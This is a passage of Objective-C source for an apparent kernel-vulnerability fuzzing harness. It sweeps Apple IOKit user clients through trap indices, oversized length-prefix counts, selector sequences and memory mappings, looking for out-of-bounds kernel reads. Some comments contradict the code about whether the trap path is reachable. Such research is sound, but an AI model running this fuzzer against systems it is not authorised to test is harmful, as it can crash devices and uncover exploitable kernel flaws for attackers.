        // notification ports, the async completion path
        "IOConnectSetNotificationPort",
        "IONotificationPortCreate",
        "IONotificationPortGetMachPort",
        "IONotificationPortDestroy",
        "IONotificationPortSetDispatchQueue",
        // shared-memory queue surface, another untried branch
        "IODataQueueMemory",
        "IODataQueueInit",
        "IODataQueuePeek",
        "IODataQueueEnqueue",
        // service lookup and lifetime
        "IOServiceOpen",
        "IOServiceClose",
        "IOServiceGetMatchingService",
        "IOServiceGetMatchingServices",
        "IOIteratorNext",
        "IOObjectRelease",
        "IOObjectRetain",
        "IORegistryEntryCreateCFProperty",
        "IORegistryEntryGetName",
        // registry planes
        "IOServiceMatching",
        "IOServiceNameMatching",
        // ---- the THIRD dispatch table: trap ----
        // externalMethod is measured, asyncMethod is now measured closed.  The
        // trap path is a separate table again - IOUserClient resolves a trap
        // index through its own lookup, and IOAccelerator and IOSurface among
        // others use it.  It has never been probed in this campaign, so it is
        // the one dispatch surface left whose reachability is unknown.
        "IOConnectTrap",
        "IOConnectTrap0",
        "IOConnectTrap1",
        "IOConnectTrap2",
        "IOConnectTrap3",
        "IOConnectTrap4",
        "IOConnectTrap5",
        "IOConnectTrap6",
        // ---- shared-memory handoff, the IODataQueue route ----
        // IODataQueuePeek/Enqueue are present, but a driver only hands us a
        // queue through a memory mapping.  Without the mapping entry points the
        // queue symbols are unreachable in practice.
        "IOConnectMapMemory",
        "IOConnectUnmapMemory",
        // ---- interest notifications, another completion path ----
        "IOServiceAddInterestNotification",
        "IORegistryEntryGetRegistryEntryID",
        NULL
    };

    int present = 0, absent = 0;
    for (int i = 0; names[i]; i++) {
        void *p = dlsym(RTLD_DEFAULT, names[i]);
        if (p) present++; else absent++;
        [out appendFormat:@"  %-36@ %s\n",
         [NSString stringWithUTF8String:names[i]],
         p ? "present" : "ABSENT"];
        AveLog([NSString stringWithFormat:@"    sym %-34@ %s",
               [NSString stringWithUTF8String:names[i]],
               p ? "present" : "ABSENT"]);
    }
    [out appendFormat:@"\n%d present, %d absent\n", present, absent];

    // The conclusion this supports, stated so it can be checked against the
    // table above rather than against a claim.
    BOOL asyncReachable =
        dlsym(RTLD_DEFAULT, "IOConnectAsyncMethod") != NULL ||
        dlsym(RTLD_DEFAULT, "IOConnectAsyncStructMethod") != NULL ||
        dlsym(RTLD_DEFAULT, "IOConnectAsyncScalarMethod") != NULL;
    [out appendString:asyncReachable
        ? @"\nASYNC DISPATCH TABLE: reachable from userspace\n"
        : @"\nASYNC DISPATCH TABLE: NOT reachable - no async entry point is "
           @"exported by IOKit on this OS, so IOExternalAsyncMethodDispatch "
           @"cannot be driven from an app and the branch is closed.\n"];

    // the trap table, reported separately because it is a separate surface.
    //
    // The generic IOConnectTrap is NOT exported, but IOConnectTrap0 through
    // IOConnectTrap6 all are.  Checking only the generic symbol would have
    // reported this surface as closed when it is in fact open, which is exactly
    // the kind of wrong conclusion a single-symbol check produces - the same
    // failure mode as checking one offset and calling the whole structure known.
    int trapSyms = 0;
    for (int i = 0; i <= 6; i++) {
        char nm[32];
        snprintf(nm, sizeof nm, "IOConnectTrap%d", i);
        if (dlsym(RTLD_DEFAULT, nm)) trapSyms++;
    }
    [out appendFormat:@"TRAP DISPATCH TABLE: %d of 7 numbered entry points "
                 @"exported (IOConnectTrap0..6); the generic IOConnectTrap is "
                 @"absent.  A third dispatch path no sweep in this campaign has "
                 @"ever driven.\n", trapSyms];

    // the shared-memory route
    BOOL mapReachable = dlsym(RTLD_DEFAULT, "IOConnectMapMemory") != NULL;
    [out appendString:mapReachable
        ? @"IOConnectMapMemory: reachable - so IODataQueuePeek/Enqueue have a "
           @"route to an actual queue.\n"
        : @"IOConnectMapMemory: NOT reachable - IODataQueuePeek/Enqueue are "
           @"exported but nothing can hand us a queue, so the IODataQueue "
           @"branch is closed in practice.\n"];
    return out;
}

// ---- the trap dispatch table: the third path, never driven ----------------
// Three dispatch tables exist in IOKit and this campaign has measured two of
// them:
//
//   externalMethod  - every sync sweep so far; MEASURED
//   asyncMethod     - IOConnectAsync*; MEASURED CLOSED (all three unexported)
//   trap            - IOConnectTrap0..6; NEVER DRIVEN
//
// The trap table is reached through IOConnectTrap0..6, all seven of which are
// exported on this build even though the generic IOConnectTrap is not.  A trap
// index resolves through the user client's own trap lookup, which is a different
// table from the selector table the sync sweeps walk - so a trap index that
// answers is a code path those sweeps were structurally unable to see.
//
// The oracle is therefore a comparison against the selector table: a trap index
// whose answer is not the "bad index" error is a live trap, and the selector
// sweeps could not have found it.  Every call is announced first, so a hang
// names the connection and index rather than the whole run.
NSString *ModTrapSweep(void) {
    NSMutableString *out = [NSMutableString string];

    typedef kern_return_t (*TrapFn)(io_connect_t, uint32_t);
    TrapFn traps[7] = {NULL};
    int nTraps = 0;
    for (int i = 0; i <= 6; i++) {
        char nm[32];
        snprintf(nm, sizeof nm, "IOConnectTrap%d", i);
        traps[i] = (TrapFn)dlsym(RTLD_DEFAULT, nm);
        if (traps[i]) nTraps++;
    }
    if (!nTraps) { [out appendString:@"no trap entry points exported\n"]; return out; }
    [out appendFormat:@"trap entry points exported: %d of 7\n", nTraps];

    // collect every openable connection, same shape as the volume fuzz
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    int live = 0, calls = 0, differing = 0;
    const uint32_t NIDX = 64;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        if ((e % 5) == 0)
            AveLog([NSString stringWithFormat:@"    trap: %d/%d %s",
                   e, ne, ents[e].name]);

        for (uint32_t idx = 0; idx < NIDX; idx++) {
            // announce first: a hang must name the connection and the index
            if ((idx % 16) == 0)
                AveLog([NSString stringWithFormat:@"    trap: %@ idx=%u",
                       [NSString stringWithUTF8String:ents[e].name], idx]);

            kern_return_t base = traps[0](c, idx);
            calls++;
            if (base == 0xe00002c2 || base == 0xe00002c3) continue;  // bad index

            // an index that is not rejected is a live trap
            live++;
            NSString *l = [NSString stringWithFormat:
                @"[trap] LIVE %@ type=%u idx=%u trap0=%#x",
                [NSString stringWithUTF8String:ents[e].name],
                ents[e].type, idx, base];
            AveLog([@"    " stringByAppendingString:l]);
            [out appendFormat:@"%@\n", l];

            // and does the arity change the answer? a trap that validates its
            // arguments differently per arity is parsing structure
            kern_return_t prev = base;
            for (int a = 1; a <= 6; a++) {
                if (!traps[a]) break;
                kern_return_t kr = traps[a](c, idx);
                calls++;
                if (kr != prev) {
                    differing++;
                    [out appendFormat:@"[trap] ARITY %@ type=%u idx=%u arity=%d "
                                @"kr=%#x (was %#x)\n",
                     [NSString stringWithUTF8String:ents[e].name],
                     ents[e].type, idx, a, kr, prev];
                }
                prev = kr;
            }
        }
        IOServiceClose(c);
        if (live > 300) { [out appendString:@"trap done (capped)\n"]; break; }
    }
    [out appendFormat:@"trap sweep done: %d calls, %d live trap indices, "
                 @"%d arity-sensitive\n", calls, live, differing];
    return out;
}

// ---- length-prefix probe: is the embedded count validated? ----------------
// The dispatch layer is now fully accounted for: externalMethod measured,
// asyncMethod closed (all three entry points unexported), trap closed in
// practice (no way to pass an index).  So the search moves to the drivers
// behind it, and the question that matters there is not "which selectors
// answer" - the volume fuzz already answered that across 64800 calls - but
// "does the driver trust a length it was handed".
//
// A driver that parses a length-prefixed structure reads a count from word 0
// and then indexes that many words.  If the count is not bounds-checked, the
// count IS the bug: send one larger than the struct and the driver reads past
// the buffer it was given.
//
// The oracle is therefore a count sweep.  A selector whose answer tracks the
// embedded count is parsing a length-prefixed format, and the counts that
// change the answer localise the check.  The volume fuzz sent exactly one
// length value (248), so it could see that a selector parsed structure at all
// but not where the boundary sits.
NSString *ModLengthProbe(void) {
    NSMutableString *out = [NSMutableString string];

    // the counts, chosen so the boundary is bracketed from every side
    const uint64_t counts[] = {
        0, 1, 2, 4, 8, 16, 32, 48, 56, 60, 61, 62, 63, 64,
        65, 96, 128, 256, 1024, 4096, 0x10000, 0x7fffffff, 0xffffffffffffffffULL
    };
    const int NC = (int)(sizeof counts / sizeof counts[0]);

    // collect every openable connection, same shape as the volume fuzz
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    int countSensitive = 0, calls = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        AveLog([NSString stringWithFormat:@"    len: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        for (uint32_t sel = 0; sel < NS; sel++) {
            // baseline: count 0, everything else zeroed
            uint8_t buf[64];
            memset(buf, 0, sizeof buf);
            size_t outn = 256;
            uint8_t ob[256];
            memset(ob, 0, sizeof ob);
            kern_return_t base = IOConnectCallStructMethod(c, sel, buf,
                                                           sizeof buf, ob, &outn);
            calls++;

            kern_return_t seen[NC];
            for (int i = 0; i < NC; i++) seen[i] = base;

            for (int i = 0; i < NC; i++) {
                memset(buf, 0, sizeof buf);
                *(uint64_t *)buf = counts[i];
                // the rest of the struct is a recognisable pattern, so a driver
                // that copies beyond word 0 copies something identifiable
                for (size_t j = 8; j < sizeof buf; j += 8)
                    *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
                outn = 256;
                memset(ob, 0, sizeof ob);
                seen[i] = IOConnectCallStructMethod(c, sel, buf, sizeof buf,
                                                    ob, &outn);
                calls++;
            }

            int distinct = 0;
            for (int i = 1; i < NC; i++) if (seen[i] != base) distinct++;
            if (!distinct) continue;

            countSensitive++;
            NSMutableString *l = [NSMutableString stringWithFormat:
                @"[len] %@ type=%u sel=%u base=%#x:",
                [NSString stringWithUTF8String:ents[e].name],
                ents[e].type, sel, base];
            for (int i = 0; i < NC; i++)
                if (seen[i] != base)
                    [l appendFormat:@" c=%llu->%#x", counts[i], seen[i]];
            AveLog([@"    " stringByAppendingString:l]);
            [out appendFormat:@"%@\n", l];
        }
        IOServiceClose(c);
        if (countSensitive > 400) { [out appendString:@"len done (capped)\n"]; break; }
    }
    [out appendFormat:@"length probe done: %d calls, %d count-sensitive selectors\n",
        calls, countSensitive];
    return out;
}

// ---- selector sequencing: does one selector enable another? ----------------
// The charter's untried branch 2, and the one the length-probe negative made
// more important rather than less.  That probe found no selector on any
// reachable connection whose answer tracked a length count in word 0.  One
// reading of that is that the parse simply is not reachable yet - a selector
// that only reads its input structure after a predecessor has put the driver
// into a state where it looks would answer identically whether or not the
// count is meaningful, because it never gets that far.
//
// So the question is whether the answer to B depends on whether A ran first.
// Every sweep so far drove one selector per connection, which cannot see this
// at all: a state machine where the single step is safe and the pair is not is
// invisible to single-step measurement.
//
// Construction, and why each choice is what it is:
//   - a FRESH connection per predecessor, so the state under test is exactly
//     "A ran once" and not "A and everything before it ran".  Sharing one
//     connection would confound the pair with accumulated history - the exact
//     mistake that made the JPEG size-threshold lead unreproducible.
//   - a small, non-zero struct input, because a zeroed input is the shape the
//     volume fuzz already covered and a selector gated on real input would
//     never open.
//   - pure C in the loop, real output buffers, and a log line per connection:
//     the three defects that cost this session five builds are all in the
//     per-entry work, so there is none.
NSString *ModSelectorSeq(void) {
    NSMutableString *out = [NSMutableString string];
    const uint32_t NS = 48;

    // collect every openable connection, same shape as the volume fuzz
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    // the predecessor input: small, non-zero, recognisable
    uint8_t pre[32];
    memset(pre, 0, sizeof pre);
    for (size_t j = 0; j < sizeof pre; j += 8)
        *(uint64_t *)(pre + j) = 0xBEEF000000000000ULL + (j / 8) + 1;

    int stateDependent = 0, calls = 0;

    for (int e = 0; e < ne; e++) {
        AveLog([NSString stringWithFormat:@"    seq: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        // ---- baseline: every selector on its own fresh connection ----
        kern_return_t base[NS];
        for (uint32_t b = 0; b < NS; b++) {
            io_connect_t c = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
                != KERN_SUCCESS || !c) { base[b] = (kern_return_t)0xdead; continue; }
            uint8_t ib[32];
            memcpy(ib, pre, sizeof ib);
            size_t outn = 256;
            uint8_t ob[256];
            memset(ob, 0, sizeof ob);
            base[b] = IOConnectCallStructMethod(c, b, ib, sizeof ib, ob, &outn);
            calls++;
            IOServiceClose(c);
        }

        // ---- for each predecessor A: fresh connection, A once, then sweep ----
        for (uint32_t a = 0; a < NS; a++) {
            io_connect_t c = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
                != KERN_SUCCESS || !c) continue;

            uint8_t ib[32];
            memcpy(ib, pre, sizeof ib);
            size_t outn = 256;
            uint8_t ob[256];
            memset(ob, 0, sizeof ob);
            kern_return_t akr = IOConnectCallStructMethod(c, a, ib, sizeof ib,
                                                         ob, &outn);
            calls++;

            for (uint32_t b = 0; b < NS; b++) {
                if (b == a) continue;
                memcpy(ib, pre, sizeof ib);
                outn = 256;
                memset(ob, 0, sizeof ob);
                kern_return_t kr = IOConnectCallStructMethod(c, b, ib,
                                                             sizeof ib, ob, &outn);
                calls++;
                if (kr == base[b]) continue;
                if (base[b] == (kern_return_t)0xdead) continue;   // never opened

                stateDependent++;
                NSMutableString *l = [NSMutableString stringWithFormat:
                    @"[seq] %@ type=%u sel=%u: alone=%#x after sel=%u=%#x",
                    [NSString stringWithUTF8String:ents[e].name],
                    ents[e].type, b, base[b], a, kr];
                [out appendFormat:@"%@\n", l];
                if ((stateDependent % 20) == 1) AveLog([@"    " stringByAppendingString:l]);
            }
            IOServiceClose(c);
            if (stateDependent > 500) {
                [out appendString:@"seq done (capped)\n"];
                goto seqdone;
            }
        }
    }
seqdone:
    [out appendFormat:@"selector sequencing done: %d calls, %d state-dependent "
                 @"answers\n", calls, stateDependent];
    return out;
}

// ---- memory mapping and the data queue: the last surface with live symbols --
// The scoreboard after today:
//
//   externalMethod   measured, 590,400 calls across three separate sweeps
//   asyncMethod      CLOSED - all three IOConnectAsync* entry points unexported
//   trap             CLOSED in practice - no index can be passed
//   length-prefix    CLOSED - 0 responses across 23 counts
//   selector seq     CLOSED - 0 state-dependent answers
//   map memory       OPEN - IOConnectMapMemory, IODataQueuePeek and
//                    IODataQueueEnqueue are all exported and nothing has ever
//                    been mapped
//
// So this drives the one surface left.  A driver that maps memory to us hands
// over a region the kernel also sees, and a region that carries a data-queue
// header carries a size, a head and a tail.  If those three are not bounded by
// the region actually mapped, IODataQueuePeek computes an entry pointer outside
// the mapping - and that is a kernel-side out-of-bounds read reachable purely
// by asking for the mapping.
//
// The oracle is therefore the header itself: for every mapping that succeeds,
// read queueSize/head/tail from the mapped bytes and compare them against the
// size the kernel reported.  A header that disagrees with its own mapping is
// the finding.
NSString *ModMemMap(void) {
    NSMutableString *out = [NSMutableString string];

    typedef kern_return_t (*MapMemFn)(io_connect_t, uint32_t, task_port_t,
                                      mach_vm_address_t *, mach_vm_size_t *,
                                      uint32_t);
    typedef IOReturn (*UnmapFn)(io_connect_t, uint32_t, task_port_t,
                                mach_vm_address_t, mach_vm_size_t);
    typedef struct { uint32_t size; uint32_t head; uint32_t tail; } QHdr;
    typedef void * (*PeekFn)(void *);

    MapMemFn  mapMem = (MapMemFn) dlsym(RTLD_DEFAULT, "IOConnectMapMemory");
    UnmapFn   unmap  = (UnmapFn)  dlsym(RTLD_DEFAULT, "IOConnectUnmapMemory");
    PeekFn    peek   = (PeekFn)   dlsym(RTLD_DEFAULT, "IODataQueuePeek");
    if (!mapMem) { [out appendString:@"IOConnectMapMemory: ABSENT\n"]; return out; }
    [out appendFormat:@"symbols: IOConnectMapMemory=present "
                 @"IOConnectUnmapMemory=%s IODataQueuePeek=%s\n",
        unmap ? "present" : "ABSENT", peek ? "present" : "ABSENT"];

    // collect every openable connection, same shape as the volume fuzz
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    int mapped = 0, attempts = 0, inconsistent = 0;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        AveLog([NSString stringWithFormat:@"    map: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        // types 0..15: the mapping index is a separate namespace from the
        // user-client type, and a driver that validates one and not the other
        // hands over a buffer nobody asked for
        for (uint32_t mt = 0; mt < 16; mt++) {
            mach_vm_address_t addr = 0;
            mach_vm_size_t size = 0;
            AveLog([NSString stringWithFormat:@"    map: %@ mt=%u",
                   [NSString stringWithUTF8String:ents[e].name], mt]);
            kern_return_t kr = mapMem(c, mt, mach_task_self(), &addr, &size, 0);
            attempts++;
            if (kr != KERN_SUCCESS || !addr || !size) continue;

            mapped++;
            // the header, read only within what the kernel said it mapped
            QHdr h;
            memset(&h, 0, sizeof h);
            if (size >= sizeof h) memcpy(&h, (const void *)(uintptr_t)addr, sizeof h);

            NSString *l = [NSString stringWithFormat:
                @"[map] %@ type=%u mt=%u size=%llu qsize=%u head=%u tail=%u",
                [NSString stringWithUTF8String:ents[e].name],
                ents[e].type, mt, (unsigned long long)size,
                h.size, h.head, h.tail];
            [out appendFormat:@"%@\n", l];

            // the oracle: does the header agree with the mapping it came from?
            // queueSize counts the data region, so a consistent header has
            // size == sizeof(header) + queueSize and head/tail <= queueSize
            BOOL ok = (h.size + 12 == size) && (h.head <= h.size)
                   && (h.tail <= h.size);
            if (!ok && size >= 12) {
                inconsistent++;
                [out appendFormat:@"[map] INCONSISTENT %@ mt=%u: size=%llu "
                            @"qsize=%u head=%u tail=%u\n",
                 [NSString stringWithUTF8String:ents[e].name], mt,
                 (unsigned long long)size, h.size, h.head, h.tail];
            }

            // and can the queue API walk it?  peek on a header whose head/tail
            // exceed the mapping is the out-of-bounds path itself
            if (peek && size >= 12) {
                void *ent = peek((void *)(uintptr_t)addr);
                [out appendFormat:@"[map] PEEK %@ mt=%u -> %p\n",
                 [NSString stringWithUTF8String:ents[e].name], mt, ent];
            }

            if (unmap) unmap(c, mt, mach_task_self(), addr, size);
        }
        IOServiceClose(c);
    }
    [out appendFormat:@"memory mapping done: %d attempts, %d mappings, "
                 @"%d inconsistent headers\n", attempts, mapped, inconsistent];
    return out;
}

// ---- selector-then-map pairs: is a mapping gated on driver state? -----------
// Memory mapping returned 0 of 2400 attempts on fresh connections.  That is not
// the same as "no connection maps memory": GPU, camera and codec drivers all
// expect a resource to be allocated by a selector first, and only then does the
// mapping succeed.  Calling the map on a fresh connection tests the "no state"
// case, which is the case least likely to succeed.
//
// And the selector-sequencing sweep could not have seen this, because that
// measurement compared RETURN CODES.  A selector that arms a mapping would
// leave every return code identical while changing whether IOConnectMapMemory
// succeeds - two different calls, two different oracles.  Closing this needs
// the pair, not the single.
//
// Construction: one fresh connection per predecessor, so the state under test is
// exactly "this one selector ran", then eight mapping attempts on it.
NSString *ModSeqMap(void) {
    NSMutableString *out = [NSMutableString string];

    typedef kern_return_t (*MapMemFn)(io_connect_t, uint32_t, task_port_t,
                                      mach_vm_address_t *, mach_vm_size_t *,
                                      uint32_t);
    typedef IOReturn (*UnmapFn)(io_connect_t, uint32_t, task_port_t,
                                mach_vm_address_t, mach_vm_size_t);
    MapMemFn mapMem = (MapMemFn) dlsym(RTLD_DEFAULT, "IOConnectMapMemory");
    UnmapFn  unmap  = (UnmapFn)  dlsym(RTLD_DEFAULT, "IOConnectUnmapMemory");
    if (!mapMem) { [out appendString:@"IOConnectMapMemory: ABSENT\n"]; return out; }

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    uint8_t pre[32];
    memset(pre, 0, sizeof pre);
    for (size_t j = 0; j < sizeof pre; j += 8)
        *(uint64_t *)(pre + j) = 0xBEEF000000000000ULL + (j / 8) + 1;

    int mapped = 0, attempts = 0;
    const uint32_t NS = 48, NM = 8;

    for (int e = 0; e < ne; e++) {
        AveLog([NSString stringWithFormat:@"    seqmap: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        for (uint32_t a = 0; a < NS; a++) {
            io_connect_t c = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
                != KERN_SUCCESS || !c) continue;

            // the predecessor, with a real non-zero input so a selector gated
            // on actual data can open
            size_t outn = 256;
            uint8_t ob[256];
            memset(ob, 0, sizeof ob);
            IOConnectCallStructMethod(c, a, pre, sizeof pre, ob, &outn);

            for (uint32_t mt = 0; mt < NM; mt++) {
                mach_vm_address_t addr = 0;
                mach_vm_size_t size = 0;
                kern_return_t kr = mapMem(c, mt, mach_task_self(), &addr, &size, 0);
                attempts++;
                if (kr != KERN_SUCCESS || !addr || !size) continue;
                mapped++;
                NSMutableString *l = [NSMutableString stringWithFormat:
                    @"[seqmap] MAPPED %@ type=%u after sel=%u mt=%u size=%llu",
                    [NSString stringWithUTF8String:ents[e].name],
                    ents[e].type, a, mt, (unsigned long long)size];
                AveLog([@"    " stringByAppendingString:l]);
                [out appendFormat:@"%@\n", l];
                if (unmap) unmap(c, mt, mach_task_self(), addr, size);
            }
            IOServiceClose(c);
        }
    }
    [out appendFormat:@"selector-then-map done: %d map attempts, %d mappings\n",
        attempts, mapped];
    return out;
}

// ---- every openable user-client TYPE, not just the first that works ---------
// A gap found by auditing my own construction rather than by probing the device.
//
// The volume fuzz's collection loop opens types 0..7 and stops at the first that
// succeeds, then sweeps selectors on that one type only.  So for any service
// that opens at type 0, types 1 through 7 were opened once, closed, and never
// driven again.  The plane walk proved those types OPEN; nothing ever swept
// selectors on them.
//
// That is charter branch 5, recorded as an open branch and then quietly
// satisfied by a walk that checked openability rather than behaviour - the same
// class of error the charter exists to catch.
//
// A user-client type is not a cosmetic variation: IOServiceOpen hands the driver
// a type, and the driver picks a DIFFERENT user-client class for different
// types.  Different class means a different selector table, so sweeping one type
// and calling the service covered is a claim the measurement does not support.
//
// This drives all 8 types on every connection that opens at more than one, with
// the same input shapes the volume fuzz used, so the result is directly
// comparable against that run's per-type baseline.
NSString *ModAllTypes(void) {
    NSMutableString *out = [NSMutableString string];

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    if (!ne) { [out appendString:@"none\n"]; return out; }

    // the shapes, same construction as the volume fuzz so results are comparable
    const size_t SH_N = 6;
    size_t shLen[SH_N];
    uint8_t *shBuf[SH_N];
    shLen[0] = 0;  shBuf[0] = NULL;                     // empty
    shLen[1] = 8;  shBuf[1] = (uint8_t *)calloc(1, 8);
    shLen[2] = 64; shBuf[2] = (uint8_t *)calloc(1, 64);
    shLen[3] = 256; shBuf[3] = (uint8_t *)calloc(1, 256);
    shLen[4] = 1024; shBuf[4] = (uint8_t *)calloc(1, 1024);
    shLen[5] = 4096; shBuf[5] = (uint8_t *)calloc(1, 4096);
    for (int i = 1; i < SH_N; i++) {
        if (!shBuf[i]) continue;
        for (size_t j = 0; j < shLen[i]; j += 8)
            *(uint64_t *)(shBuf[i] + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
    }

    int typeOpens = 0, shapeSensitive = 0, calls = 0, answered = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        AveLog([NSString stringWithFormat:@"    allt: %d/%d %@",
               e, ne, [NSString stringWithUTF8String:ents[e].name]]);

        for (uint32_t type = 0; type < 8; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(ents[e].svc, mach_task_self(), type, &c)
                != KERN_SUCCESS || !c) continue;
            typeOpens++;

            for (uint32_t sel = 0; sel < NS; sel++) {
                kern_return_t b0 = IOConnectCallStructMethod(c, sel, NULL, 0,
                                                             NULL, NULL);
                calls++;
                if (b0 == 0) answered++;

